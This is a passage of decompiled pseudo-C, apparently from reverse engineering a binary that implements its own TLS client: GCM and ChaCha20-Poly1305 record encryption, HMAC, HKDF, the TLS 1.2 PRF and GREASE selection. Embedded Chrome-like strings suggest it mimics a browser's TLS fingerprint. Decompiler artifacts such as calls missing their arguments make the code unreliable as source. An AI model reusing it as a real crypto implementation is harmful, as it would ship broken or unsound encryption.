    pbVar5 = (byte *)((int)puVar1 + iVar7);
    iVar7 = iVar7 + 1;
    *pbVar4 = *pbVar5 ^ *pbVar4;
    pbVar4 = pbVar4 + 1;
  } while (iVar7 != 0x10);
  ghash_mult(local_40,param_1);
  (**(code **)(iVar10 + -0x7e7c))(param_6,local_40,0x10);
  return;
}

// ---- tls12_suite_info @ 00027dc8 ----

int tls12_suite_info(uint param_1,undefined4 *param_2)

{
  *param_2 = 0x10;
  param_2[1] = 1;
  param_2[2] = 0;
  if (param_1 != 0xc030) {
    if (0xc030 < param_1) {
      if (1 < (param_1 + 0x3358 & 0xffff)) {
        return -1;
      }
      *param_2 = 0x20;
      param_2[1] = 0;
      return 0;
    }
    if (param_1 != 0xc02c) {
      return -(uint)((param_1 & 0xfffb) != 0xc02b);
    }
  }
  *param_2 = 0x20;
  param_2[2] = 1;
  return 0;
}

// ---- gcm_open_key @ 00027e5c ----

uint gcm_open_key(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                 shift_count_type param_5,undefined4 param_6,undefined4 param_7,undefined4 param_8,
                 int param_9,uint param_10)

{
  uint uVar1;
  byte *pbVar2;
  byte *pbVar3;
  byte bVar5;
  uint uVar4;
  undefined1 *puVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  int iVar10;
  DItype DVar11;
  undefined4 in_stack_fffffe60;
  undefined4 in_stack_fffffe64;
  undefined1 auStack_190 [240];
  undefined1 local_a0 [16];
  undefined1 auStack_90 [12];
  int local_84;
  byte local_80 [16];
  undefined1 local_70 [16];
  undefined1 auStack_60 [12];
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined1 *local_30;
  
  if (0xf < param_10) {
    aes_expand_key(param_1,param_2,auStack_190);
    local_40 = 0;
    local_3c = 0;
    local_38 = 0;
    local_34 = 0;
    local_50 = 0;
    local_4c = 0;
    local_48 = 0;
    local_44 = 0;
    aes_crypt(auStack_190,param_2,&local_50,&local_40);
    (*(code *)PTR_memcpy_0008ffd4)(auStack_60,param_3,0xc);
    uVar7 = param_10 - 0x10;
    iVar10 = 0x38;
    puVar6 = auStack_60;
    do {
      local_30 = puVar6;
      DVar11 = __lshrdi3(CONCAT44(in_stack_fffffe60,in_stack_fffffe64),param_5);
      iVar10 = iVar10 + -8;
      puVar6 = local_30 + 1;
      local_30[4] = (byte)DVar11 ^ local_30[4];
    } while (iVar10 != -8);
    local_30 = local_70;
    local_54 = 1;
    aes_crypt(auStack_190,param_2,auStack_60,local_30);
    gcm_ghash(&local_40,param_7,param_8,param_9,uVar7,local_80);
    puVar6 = local_30;
    iVar10 = 0;
    pbVar2 = local_80;
    do {
      pbVar3 = puVar6 + iVar10;
      iVar10 = iVar10 + 1;
      *pbVar2 = *pbVar3 ^ *pbVar2;
      pbVar2 = pbVar2 + 1;
    } while (iVar10 != 0x10);
    iVar8 = param_9 + param_10;
    iVar10 = 0;
    bVar5 = 0;
    do {
      pbVar2 = local_80 + iVar10;
      iVar10 = iVar10 + 1;
      bVar5 = bVar5 | *pbVar2 ^ *(byte *)(iVar8 + -0x10);
      iVar8 = iVar8 + 1;
    } while (iVar10 != 0x10);
    if (bVar5 == 0) {
      (*(code *)PTR_memcpy_0008ffd4)(auStack_90,auStack_60,0x10);
      iVar10 = 1;
      puVar6 = local_a0;
      for (uVar9 = 0; iVar10 = iVar10 + 1, uVar9 < uVar7; uVar9 = uVar9 + 0x10) {
        local_84 = iVar10;
        aes_crypt(auStack_190,param_2,auStack_90);
        uVar4 = uVar7 - uVar9;
        pbVar2 = (byte *)(param_9 + uVar9);
        if (0x10 < uVar4) {
          uVar4 = 0x10;
        }
        for (uVar1 = 0; uVar1 != uVar4; uVar1 = uVar1 + 1) {
          *pbVar2 = puVar6[uVar1] ^ *pbVar2;
          pbVar2 = pbVar2 + 1;
        }
      }
      return uVar7;
    }
  }
  return 0xffffffff;
}

// ---- hmac_sha256 @ 00028104 ----

void hmac_sha256(undefined4 param_1,undefined4 param_2)

{
  byte bVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  byte *pbVar5;
  undefined1 auStack_170 [112];
  byte local_100 [64];
  byte local_c0 [64];
  undefined1 auStack_80 [96];
  undefined1 *local_20;
  
  uVar2 = (*(code *)PTR_memset_0008fea8)(auStack_80,0,0x40);
  iVar3 = (*(code *)PTR_memcpy_0008ffd4)(uVar2,param_1,param_2);
  iVar4 = 0;
  do {
    bVar1 = *(byte *)(iVar3 + iVar4);
    local_c0[iVar4] = bVar1 ^ 0x36;
    pbVar5 = local_100 + iVar4;
    iVar4 = iVar4 + 1;
    *pbVar5 = bVar1 ^ 0x5c;
  } while (iVar4 != 0x40);
  local_20 = auStack_170;
  sha256_init();
  sha256_update();
  sha256_update();
  sha256_final();
  sha256_init(local_20,local_100,0x40);
  sha256_update();
  sha256_update();
  sha256_final();
  return;
}

// ---- hmac_sha384 @ 00028274 ----

void hmac_sha384(undefined4 param_1,undefined4 param_2)

{
  byte bVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  byte *pbVar5;
  undefined1 auStack_2a0 [208];
  byte local_1d0 [128];
  byte local_150 [128];
  undefined1 auStack_d0 [176];
  undefined1 *local_20;
  
  uVar2 = (*(code *)PTR_memset_0008fea8)(auStack_d0,0,0x80);
  iVar3 = (*(code *)PTR_memcpy_0008ffd4)(uVar2,param_1,param_2);
  iVar4 = 0;
  do {
    bVar1 = *(byte *)(iVar3 + iVar4);
    local_150[iVar4] = bVar1 ^ 0x36;
    pbVar5 = local_1d0 + iVar4;
    iVar4 = iVar4 + 1;
    *pbVar5 = bVar1 ^ 0x5c;
  } while (iVar4 != 0x80);
  local_20 = auStack_2a0;
  sha384_init();
  sha384_update();
  sha384_update();
  sha384_final();
  sha384_init(local_20,local_1d0,0x80);
  sha384_update();
  sha384_update();
  sha384_final();
  return;
}

// ---- hkdf_expand_label @ 000283e4 ----

void hkdf_expand_label(undefined4 param_1,undefined4 param_2,int param_3,int param_4,int param_5,
                      uint param_6)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  char cVar7;
  char local_380 [9];
  char acStack_377 [503];
  char acStack_180 [300];
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  int local_30;
  
  local_380[0] = '\0';
  local_380[1] = (char)param_6;
  local_380[2] = (*(code *)PTR_strlen_0008ff0c)(param_2);
  local_380[2] = local_380[2] + '\x06';
  (*(code *)PTR_memcpy_0008ffd4)
            (local_380 + 3,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c4c,6);
  uVar1 = (*(code *)PTR_strlen_0008ff0c)(param_2);
  (*(code *)PTR_memcpy_0008ffd4)(acStack_377,param_2,uVar1);
  iVar2 = (*(code *)PTR_strlen_0008ff0c)(param_2);
  iVar3 = iVar2 + 10;
  acStack_377[iVar2] = (char)param_4;
  if ((param_4 != 0) && (param_3 != 0)) {
    (*(code *)PTR_memcpy_0008ffd4)(local_380 + iVar3,param_3,param_4);
    iVar3 = iVar3 + param_4;
  }
  local_54 = 0;
  local_50 = 0;
  local_4c = 0;
  local_48 = 0;
  local_44 = 0;
  local_40 = 0;
  local_3c = 0;
  local_38 = 0;
  cVar7 = '\x01';
  uVar5 = 0;
  do {
    iVar6 = (uint)(uVar5 != 0) * 0x20;
    iVar2 = iVar3 + iVar6;
    local_30 = iVar2 + 1;
    if (uVar5 != 0) {
      (*(code *)PTR_memcpy_0008ffd4)(acStack_180,&local_54,0x20);
    }
    (*(code *)PTR_memcpy_0008ffd4)(acStack_180 + iVar6,local_380,iVar3);
    iVar6 = local_30;
    acStack_180[iVar2] = cVar7;
    hmac_sha256(param_1,0x20,acStack_180,iVar6,&local_54);
    cVar7 = cVar7 + '\x01';
    uVar4 = param_6 - uVar5;
    if (0x20 < uVar4) {
      uVar4 = 0x20;
    }
    (*(code *)PTR_memcpy_0008ffd4)(param_5 + uVar5,&local_54,uVar4);
    uVar5 = uVar5 + uVar4;
  } while (uVar5 < param_6);
  return;
}

// ---- tls12_prf @ 00028610 ----

void tls12_prf(int param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
              undefined4 param_5,int param_6,int param_7,uint param_8)

{
  int iVar1;
  void *__ptr;
  uint uVar2;
  size_t __size;
  uint uVar3;
  code *pcVar4;
  undefined1 auStack_8d8 [2096];
  undefined1 auStack_a8 [48];
  undefined1 auStack_78 [48];
  int local_48;
  undefined1 *local_44;
  uint local_40;
  code *local_3c;
  code *local_38;
  int local_34;
  uint local_30;
  
  local_34 = param_7;
  local_40 = param_8;
  uVar2 = 0x20;
  if (param_1 != 0) {
    uVar2 = 0x30;
  }
  local_48 = param_4;
  iVar1 = (*(code *)PTR_strlen_0008ff0c)(param_4);
  __size = iVar1 + param_6;
  __ptr = malloc(__size);
  if (__ptr == (void *)0x0) {
    return;
  }
  (*(code *)PTR_memcpy_0008ffd4)(__ptr,local_48,iVar1);
  (*(code *)PTR_memcpy_0008ffd4)((int)__ptr + iVar1,param_5,param_6);
  if (param_1 == 0) {
    pcVar4 = (code *)(PTR_LAB_00090124 + -0x7efc);
  }
  else {
    pcVar4 = (code *)(PTR_LAB_00090124 + -0x7d8c);
  }
  uVar3 = 0;
  (*pcVar4)(param_2,param_3,__ptr,__size,auStack_78);
  local_48 = 4;
  local_3c = (code *)(PTR_LAB_00090124 + -0x7efc);
  local_38 = (code *)(PTR_LAB_00090124 + -0x7d8c);
  do {
    (*(code *)PTR_memcpy_0008ffd4)(auStack_8d8,auStack_78,uVar2);
    (*(code *)PTR_memcpy_0008ffd4)(auStack_8d8 + uVar2,__ptr,__size);
    local_44 = auStack_a8;
    pcVar4 = local_3c;
    if (param_1 != 0) {
      pcVar4 = local_38;
    }
    (*pcVar4)(param_2,param_3,auStack_8d8,uVar2 + __size,local_44);
    local_30 = local_40 - uVar3;
    if (uVar2 < local_40 - uVar3) {
      local_30 = uVar2;
    }
    (*(code *)PTR_memcpy_0008ffd4)(local_34 + uVar3,local_44);
    uVar3 = uVar3 + local_30;
    if (local_40 <= uVar3) break;
    pcVar4 = local_3c;
    if (param_1 != 0) {
      pcVar4 = local_38;
    }
    (*pcVar4)(param_2,param_3,auStack_78,uVar2,auStack_78);
    local_48 = local_48 + -1;
  } while (local_48 != 0);
  free(__ptr);
  return;
}

// ---- tls_recv_record @ 000288c0 ----

undefined4
tls_recv_record(undefined4 param_1,undefined1 *param_2,int param_3,uint *param_4,uint param_5)

{
  bool bVar1;
  int iVar2;
  undefined4 uVar3;
  uint uVar4;
  uint uVar5;
  undefined1 local_28 [4];
  undefined1 local_24;
  
  uVar4 = 0;
  do {
    iVar2 = (*(code *)PTR_read_0008ffb4)(param_1,local_28 + uVar4,5 - uVar4);
    uVar4 = uVar4 + iVar2;
    if (iVar2 < 1) goto LAB_00028930;
  } while (uVar4 < 5);
  *param_2 = local_28[0];
  uVar4 = (uint)CONCAT11(local_28[3],local_24);
  uVar5 = 0;
  if (param_5 < uVar4) {
LAB_00028930:
    uVar3 = 0xffffffff;
  }
  else {
    bVar1 = uVar4 != 0;
    while (bVar1) {
      iVar2 = (*(code *)PTR_read_0008ffb4)(param_1,param_3 + uVar5,uVar4 - uVar5);
      uVar5 = uVar5 + iVar2;
      if (iVar2 < 1) goto LAB_00028930;
      bVar1 = uVar5 < uVar4;
    }
    *param_4 = uVar4;
    uVar3 = 0;
  }
  return uVar3;
}

// ---- cp_open @ 000289d4 ----

uint cp_open(undefined4 param_1,undefined4 param_2,shift_count_type param_3,undefined4 param_4,
            undefined4 param_5,uint param_6,int param_7,uint param_8)

{
  uint uVar1;
  byte *pbVar2;
  byte bVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  undefined1 *puVar7;
  uint uVar8;
  DItype DVar9;
  undefined4 in_stack_ffffbf40;
  undefined4 in_stack_ffffbf44;
  undefined1 auStack_40b0 [16448];
  undefined4 local_70;
  undefined4 local_6c;
  undefined4 local_68;
  undefined4 local_64;
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  byte local_50 [16];
  undefined1 auStack_40 [4];
  byte local_3c [12];
  undefined4 *local_30;
  
  if (0xf < param_8) {
    (*(code *)PTR_memcpy_0008ffd4)(auStack_40,param_2,0xc);
    iVar5 = 0x38;
    puVar7 = auStack_40;
    do {
      DVar9 = __lshrdi3(CONCAT44(in_stack_ffffbf40,in_stack_ffffbf44),param_3);
      iVar5 = iVar5 + -8;
      puVar7[4] = (byte)DVar9 ^ puVar7[4];
      puVar7 = puVar7 + 1;
    } while (iVar5 != -8);
    local_30 = &local_70;
    local_70 = 0;
    local_6c = 0;
    local_68 = 0;
    local_64 = 0;
    local_60 = 0;
    local_5c = 0;
    local_58 = 0;
    local_54 = 0;
    chacha20_crypt(param_1,auStack_40,0,local_30,0x20);
    (*(code *)PTR_memcpy_0008ffd4)(auStack_40b0,param_5,param_6);
    uVar8 = param_8 - 0x10;
    uVar1 = param_6;
    do {
      uVar6 = uVar1 + 1;
      auStack_40b0[uVar1] = 0;
      uVar1 = uVar6;
    } while ((uVar6 & 0xf) != 0);
    (*(code *)PTR_memcpy_0008ffd4)(auStack_40b0 + uVar6,param_7,uVar8);
    for (uVar6 = uVar8 + uVar6; (uVar6 & 0xf) != 0; uVar6 = uVar6 + 1) {
      auStack_40b0[uVar6] = 0;
    }
    iVar5 = 0;
    do {
      iVar4 = iVar5 + uVar6;
      iVar5 = iVar5 + 1;
      auStack_40b0[iVar4] = (char)param_6;
      param_6 = 0;
    } while (iVar5 != 8);
    iVar5 = uVar6 + 8;
    uVar1 = uVar8;
    do {
      auStack_40b0[iVar5] = (char)uVar1;
      iVar5 = iVar5 + 1;
      uVar1 = uVar1 >> 8;
    } while (uVar6 + 0x10 != iVar5);
    poly1305_auth(local_50,auStack_40b0,uVar6 + 0x10,local_30);
    iVar4 = param_7 + param_8;
    iVar5 = 0;
    bVar3 = 0;
    do {
      pbVar2 = local_50 + iVar5;
      iVar5 = iVar5 + 1;
      bVar3 = bVar3 | *pbVar2 ^ *(byte *)(iVar4 + -0x10);
      iVar4 = iVar4 + 1;
    } while (iVar5 != 0x10);
    if (bVar3 == 0) {
      chacha20_crypt(param_1,auStack_40,1,param_7,uVar8);
      return uVar8;
    }
  }
  return 0xffffffff;
}

// ---- tls_send_record_12 @ 00028c40 ----

int tls_send_record_12(undefined4 param_1,undefined1 param_2,undefined4 param_3,int param_4)

{
  int iVar1;
  int iVar2;
  undefined1 local_18;
  undefined1 local_17;
  undefined1 local_16;
  undefined1 local_15;
  undefined1 local_14;
  
  local_17 = 3;
  local_16 = 3;
  local_15 = (undefined1)((uint)param_4 >> 8);
  local_14 = (undefined1)param_4;
  local_18 = param_2;
  iVar1 = (*(code *)PTR_write_0008ffc4)(param_1,&local_18,5);
  iVar2 = -1;
  if ((iVar1 == 5) && (iVar2 = 0, param_4 != 0)) {
    iVar2 = (*(code *)PTR_write_0008ffc4)(param_1,param_3,param_4);
    iVar2 = -(uint)(param_4 != iVar2);
  }
  return iVar2;
}

// ---- secure_fill @ 00028cf0 ----

void secure_fill(undefined4 param_1,int param_2)

{
  long lVar1;
  int iVar2;
  
  lVar1 = syscall(0x1101,param_1,param_2,0);
  if (lVar1 != param_2) {
    iVar2 = open(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a38,0);
    if (-1 < iVar2) {
      (*(code *)PTR_read_0008ffb4)(iVar2,param_1,param_2);
      (*(code *)PTR_close_0008fecc)(iVar2);
      return;
    }
  }
  return;
}

// ---- pick_grease @ 00028da0 ----

undefined2 pick_grease(void)

{
  byte local_10 [12];
  
  secure_fill(local_10,1);
  return *(undefined2 *)
          (PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + (local_10[0] & 0xf) * 2 + 0x7da4);
}

// ---- cp_seal.constprop.0 @ 00028df8 ----

void cp_seal_constprop_0(undefined4 param_1,undefined4 param_2,shift_count_type param_3,
                        undefined4 param_4,undefined4 param_5,uint param_6,undefined4 param_7,
                        uint param_8,int param_9,int *param_10)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  undefined1 *puVar5;
  DItype DVar6;
  undefined4 in_stack_ffffbf58;
  undefined4 in_stack_ffffbf5c;
  undefined1 auStack_4098 [16448];
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined1 auStack_38 [4];
  byte local_34 [12];
  
  (*(code *)PTR_memcpy_0008ffd4)(auStack_38,param_2,0xc);
  iVar4 = 0x38;
  puVar5 = auStack_38;
  do {
    DVar6 = __lshrdi3(CONCAT44(in_stack_ffffbf58,in_stack_ffffbf5c),param_3);
    iVar4 = iVar4 + -8;
    puVar5[4] = (byte)DVar6 ^ puVar5[4];
    puVar5 = puVar5 + 1;
  } while (iVar4 != -8);
  local_58 = 0;
  local_54 = 0;
  local_50 = 0;
  local_4c = 0;
  local_48 = 0;
  local_44 = 0;
  local_40 = 0;
  local_3c = 0;
  chacha20_crypt(param_1,auStack_38,0,&local_58,0x20);
  (*(code *)PTR_memcpy_0008ffd4)(param_9,param_7,param_8);
  chacha20_crypt(param_1,auStack_38,1,param_9,param_8);
  (*(code *)PTR_memcpy_0008ffd4)(auStack_4098,param_5,param_6);
  uVar1 = param_6;
  do {
    uVar3 = uVar1 + 1;
    auStack_4098[uVar1] = 0;
    uVar1 = uVar3;
  } while ((uVar3 & 0xf) != 0);
  (*(code *)PTR_memcpy_0008ffd4)(auStack_4098 + uVar3,param_9,param_8);
  for (uVar3 = param_8 + uVar3; (uVar3 & 0xf) != 0; uVar3 = uVar3 + 1) {
    auStack_4098[uVar3] = 0;
  }
  iVar4 = 0;
  do {
    iVar2 = iVar4 + uVar3;
    iVar4 = iVar4 + 1;
    auStack_4098[iVar2] = (char)param_6;
    param_6 = 0;
  } while (iVar4 != 8);
  iVar4 = uVar3 + 8;
  uVar1 = param_8;
  do {
    auStack_4098[iVar4] = (char)uVar1;
    iVar4 = iVar4 + 1;
    uVar1 = uVar1 >> 8;
  } while (uVar3 + 0x10 != iVar4);
  poly1305_auth(param_9 + param_8,auStack_4098,uVar3 + 0x10,&local_58);
  *param_10 = param_8 + 0x10;
  return;
}

// ---- gcm_seal_key.constprop.0 @ 00029028 ----

void gcm_seal_key_constprop_0
               (undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
               shift_count_type param_5,undefined4 param_6,undefined4 param_7,undefined4 param_8,
               int param_9,uint param_10,int param_11,int *param_12)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  byte *pbVar4;
  byte *pbVar5;
  byte *pbVar6;
  uint uVar7;
  int iVar8;
  undefined1 *puVar9;
  DItype DVar10;
  undefined4 in_stack_fffffe70;
  undefined4 in_stack_fffffe74;
  undefined1 auStack_180 [240];
  byte local_90 [16];
  undefined1 auStack_80 [12];
  int local_74;
  byte local_70 [16];
  undefined1 auStack_60 [4];
  byte local_5c [8];
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  int local_30;
  
  aes_expand_key(param_1,param_2,auStack_180);
  local_40 = 0;
  local_3c = 0;
  local_38 = 0;
  local_34 = 0;
  local_50 = 0;
  local_4c = 0;
  local_48 = 0;
  local_44 = 0;
  aes_crypt(auStack_180,param_2,&local_50,&local_40);
  (*(code *)PTR_memcpy_0008ffd4)(auStack_60,param_3,0xc);
  iVar8 = 0x38;
  puVar9 = auStack_60;
  do {
    DVar10 = __lshrdi3(CONCAT44(in_stack_fffffe70,in_stack_fffffe74),param_5);
    iVar8 = iVar8 + -8;
    puVar9[4] = (byte)DVar10 ^ puVar9[4];
    puVar9 = puVar9 + 1;
  } while (iVar8 != -8);
  local_54 = 1;
  aes_crypt(auStack_180,param_2,auStack_60,local_70);
  (*(code *)PTR_memcpy_0008ffd4)(auStack_80,auStack_60,0x10);
  iVar8 = 1;
  for (uVar7 = 0; uVar7 < param_10; uVar7 = uVar7 + 0x10) {
    local_74 = iVar8 + 1;
    local_30 = iVar8 + 1;
    aes_crypt(auStack_180,param_2,auStack_80,local_90);
    uVar3 = param_10 - uVar7;
    if (0x10 < uVar3) {
      uVar3 = 0x10;
    }
    uVar1 = 0;
    do {
      pbVar4 = (byte *)(param_9 + uVar7 + uVar1);
      pbVar6 = local_90 + uVar1;
      pbVar5 = (byte *)(param_11 + uVar7 + uVar1);
      uVar1 = uVar1 + 1;
      *pbVar5 = *pbVar4 ^ *pbVar6;
    } while (uVar3 != uVar1);
    iVar8 = local_30;
  }
  gcm_ghash(&local_40,param_7,param_8,param_11,param_10,local_90);
  iVar8 = 0;
  do {
    pbVar4 = local_90 + iVar8;
    pbVar5 = local_70 + iVar8;
    iVar2 = param_10 + iVar8;
    iVar8 = iVar8 + 1;
    *(byte *)(param_11 + iVar2) = *pbVar4 ^ *pbVar5;
  } while (iVar8 != 0x10);
  *param_12 = param_10 + 0x10;
  return;
}

// ---- app_write_12 @ 0002929c ----

undefined4 app_write_12(undefined4 *param_1,int param_2,uint param_3)

{
  undefined1 uVar1;
  undefined *puVar2;
  int iVar3;
  int iVar4;
  undefined1 *puVar5;
  undefined4 uVar6;
  uint uVar7;
  undefined1 *puVar8;
  byte *pbVar9;
  uint uVar10;
  uint uVar11;
  undefined4 *puVar12;
  DItype DVar13;
  undefined2 *in_stack_ffff7ed8;
  undefined4 in_stack_ffff7edc;
  undefined4 local_8100;
  undefined4 local_80fc;
  undefined1 auStack_80f8 [16440];
  undefined1 auStack_40c0 [16448];
  undefined2 local_80;
  undefined1 local_7e;
  undefined1 local_7d;
  undefined1 local_7c;
  undefined1 auStack_7b [11];
  undefined1 auStack_70 [4];
  undefined4 local_6c;
  undefined4 local_68;
  int local_64;
  undefined1 *local_60;
  undefined4 local_58;
  undefined4 local_54;
  undefined2 local_50;
  undefined1 local_4e;
  undefined1 local_4d;
  undefined1 local_4c;
  int local_48 [2];
  undefined1 *local_40;
  code *local_3c;
  undefined *local_38;
  undefined1 *local_30;
  undefined4 local_2c;
  
  iVar3 = tls12_suite_info(*(undefined2 *)(param_1 + 1),&local_64);
  uVar6 = 0xffffffff;
  if (-1 < iVar3) {
    local_40 = auStack_70;
    local_3c = (code *)(PTR_LAB_00090124 + -0x7208);
    local_38 = PTR_LAB_00090124;
    uVar11 = 0;
    do {
      uVar10 = param_3 - uVar11;
      if (0x4000 < uVar10) {
        uVar10 = 0x4000;
      }
      local_2c = param_1[0x19];
      local_30 = (undefined1 *)param_1[0x18];
      puVar12 = &local_58;
      iVar3 = 0;
      do {
        DVar13 = __lshrdi3(CONCAT44(in_stack_ffff7ed8,in_stack_ffff7edc),(shift_count_type)local_30)
        ;
        iVar3 = iVar3 + 8;
        *(char *)((int)puVar12 + 7) = (char)DVar13;
        puVar12 = (undefined4 *)((int)puVar12 + -1);
      } while (iVar3 != 0x40);
      uVar1 = (undefined1)(uVar10 >> 8);
      if (local_60 == (undefined1 *)0x0) {
        local_30 = local_60;
        (*(code *)PTR_memcpy_0008ffd4)(local_40,param_1 + 10,0xc);
        puVar5 = auStack_70;
        puVar8 = local_30;
        do {
          pbVar9 = (byte *)((int)&local_58 + (int)puVar8);
          puVar8 = puVar8 + 1;
          puVar5[4] = *pbVar9 ^ puVar5[4];
          puVar5 = puVar5 + 1;
        } while (puVar8 != (undefined1 *)0x8);
        local_80 = 0x1703;
        local_7e = 3;
        local_7d = uVar1;
        local_7c = (char)uVar10;
        (*(code *)PTR_memcpy_0008ffd4)(auStack_7b,&local_58,8);
        in_stack_ffff7edc = 0xd;
        in_stack_ffff7ed8 = &local_80;
        (*local_3c)(param_1 + 2,auStack_70,0,0,in_stack_ffff7ed8,0xd,param_2 + uVar11,uVar10,
                    auStack_40c0,local_48);
        iVar3 = local_48[0];
        (*(code *)PTR_memcpy_0008ffd4)(&local_8100,auStack_40c0,local_48[0]);
      }
      else {
        local_30 = auStack_70;
        (*(code *)PTR_memcpy_0008ffd4)(local_30,param_1 + 10,4);
        local_6c = local_58;
        local_68 = local_54;
        local_80 = 0x1703;
        local_7e = 3;
        local_7d = uVar1;
        local_7c = (char)uVar10;
        (*(code *)PTR_memcpy_0008ffd4)(auStack_7b,&local_58,8);
        if (local_64 == 0x20) {
          uVar6 = 0x20;
        }
        else {
          uVar6 = 0x10;
        }
        in_stack_ffff7edc = 0;
        in_stack_ffff7ed8 = (undefined2 *)0x0;
        gcm_seal_key_constprop_0(param_1 + 2,uVar6,local_30);
        iVar3 = local_48[0];
        local_8100 = local_58;
        local_80fc = local_54;
        (*(code *)PTR_memcpy_0008ffd4)(auStack_80f8,auStack_40c0,local_48[0]);
        iVar3 = iVar3 + 8;
      }
      uVar7 = param_1[0x19] + 1;
      param_1[0x18] = (uint)(uVar7 < (uint)param_1[0x19]) + param_1[0x18];
      puVar2 = PTR_write_0008ffc4;
      local_50 = 0x1703;
      local_4e = 3;
      param_1[0x19] = uVar7;
      local_4d = (undefined1)((uint)iVar3 >> 8);
      local_4c = (undefined1)iVar3;
      iVar4 = (*(code *)puVar2)(*param_1,&local_50,5);
      if (iVar4 != 5) {
        return 0xffffffff;
      }
      if ((iVar3 != 0) &&
         (iVar4 = (*(code *)PTR_write_0008ffc4)(*param_1,&local_8100,iVar3), iVar4 != iVar3)) {
        return 0xffffffff;
      }
      uVar11 = uVar11 + uVar10;
    } while (uVar11 < param_3);
    uVar6 = 0;
  }
  return uVar6;
}

// ---- app_write_13 @ 00029768 ----

undefined4 app_write_13(undefined4 *param_1,int param_2,uint param_3)

{
  undefined2 *puVar1;
  int iVar2;
  uint uVar3;
  undefined2 *puVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  uint uVar7;
  uint uVar8;
  undefined2 *puVar9;
  undefined4 *puVar10;
  undefined2 *puVar11;
  undefined4 *puVar12;
  undefined2 auStack_8068 [8208];
  undefined1 auStack_4048 [16400];
  undefined2 local_38;
  undefined1 local_36;
  undefined1 local_35;
  undefined1 local_34;
  undefined4 local_30 [2];
  
  uVar8 = 0;
  iVar2 = 0;
  while( true ) {
    uVar7 = param_3 + iVar2;
    if (0x4000 < uVar7) {
      uVar7 = 0x4000;
    }
    puVar1 = (undefined2 *)(*(code *)PTR_memcpy_0008ffd4)(auStack_4048,param_2 + uVar8,uVar7);
    auStack_4048[uVar7] = 0x17;
    local_38 = 0x1703;
    local_36 = 3;
    local_35 = (undefined1)(uVar7 + 0x11 >> 8);
    local_34 = (undefined1)(uVar7 + 0x11);
    uVar5 = param_1[0x19];
    puVar4 = (undefined2 *)param_1[0x18];
    puVar6 = (undefined4 *)(uVar7 + 1);
    if (*(short *)(param_1 + 1) == 0x1301) {
      puVar10 = (undefined4 *)0x5;
      puVar9 = &local_38;
      puVar11 = puVar1;
      puVar12 = puVar6;
      gcm_seal_key_constprop_0
                (param_1 + 2,0x10,param_1 + 10,uVar5,puVar4,uVar5,puVar9,5,puVar1,puVar6,
                 auStack_8068,local_30);
      puVar1 = puVar9;
      puVar6 = puVar10;
    }
    else {
      puVar12 = local_30;
      uVar5 = 5;
      puVar4 = &local_38;
      puVar11 = auStack_8068;
      cp_seal_constprop_0(param_1 + 2);
    }
    uVar3 = param_1[0x19] + 1;
    param_1[0x18] = (uint)(uVar3 < (uint)param_1[0x19]) + param_1[0x18];
    param_1[0x19] = uVar3;
    iVar2 = tls_send_record_12(*param_1,0x17,auStack_8068,local_30[0],puVar4,uVar5,puVar1,puVar6,
                               puVar11,puVar12);
    uVar8 = uVar8 + uVar7;
    if (iVar2 < 0) break;
    iVar2 = -uVar8;
    if (param_3 <= uVar8) {
      return 0;
    }
  }
  return 0xffffffff;
}

// ---- app_read @ 00029968 ----

uint app_read(undefined4 *param_1,undefined4 param_2,uint param_3)

{
  char cVar1;
  int iVar2;
  undefined1 *puVar3;
  byte *pbVar4;
  uint uVar5;
  uint uVar6;
  undefined4 *puVar7;
  undefined4 *puVar8;
  DItype DVar9;
  undefined4 uVar10;
  undefined4 in_stack_ffffbe74;
  char cStack_4171;
  undefined4 local_4170 [4160];
  undefined3 local_70;
  undefined1 uStack_6d;
  undefined1 local_6c;
  undefined3 uStack_6b;
  undefined2 local_68;
  undefined1 local_66;
  undefined1 local_65;
  undefined1 local_64;
  undefined1 auStack_60 [4];
  undefined4 local_5c;
  undefined4 local_58;
  int local_54;
  int local_50;
  undefined4 local_48;
  undefined4 local_44;
  undefined1 uStack_41;
  uint local_40;
  char local_3c [4];
  uint *local_38;
  undefined4 local_34;
  uint local_30;
  uint local_2c;
  
  while( true ) {
    local_38 = &local_40;
    puVar7 = local_4170;
    do {
      uVar10 = 0x4100;
      iVar2 = tls_recv_record(*param_1,local_3c,puVar7);
      if (iVar2 < 0) {
        return 0xffffffff;
      }
      if (local_3c[0] == '\x15') {
        return 0xffffffff;
      }
    } while (local_3c[0] != '\x17');
    if (*(short *)((int)param_1 + 6) != 0x304) break;
    _local_70 = CONCAT31(0x170303,(char)(local_40 >> 8));
    in_stack_ffffbe74 = param_1[0x1b];
    _local_6c = CONCAT13((char)local_40,uStack_6b);
    if (*(short *)(param_1 + 1) == 0x1301) {
      iVar2 = gcm_open_key(param_1 + 0xd,0x10,param_1 + 0x15,in_stack_ffffbe74,param_1[0x1a],
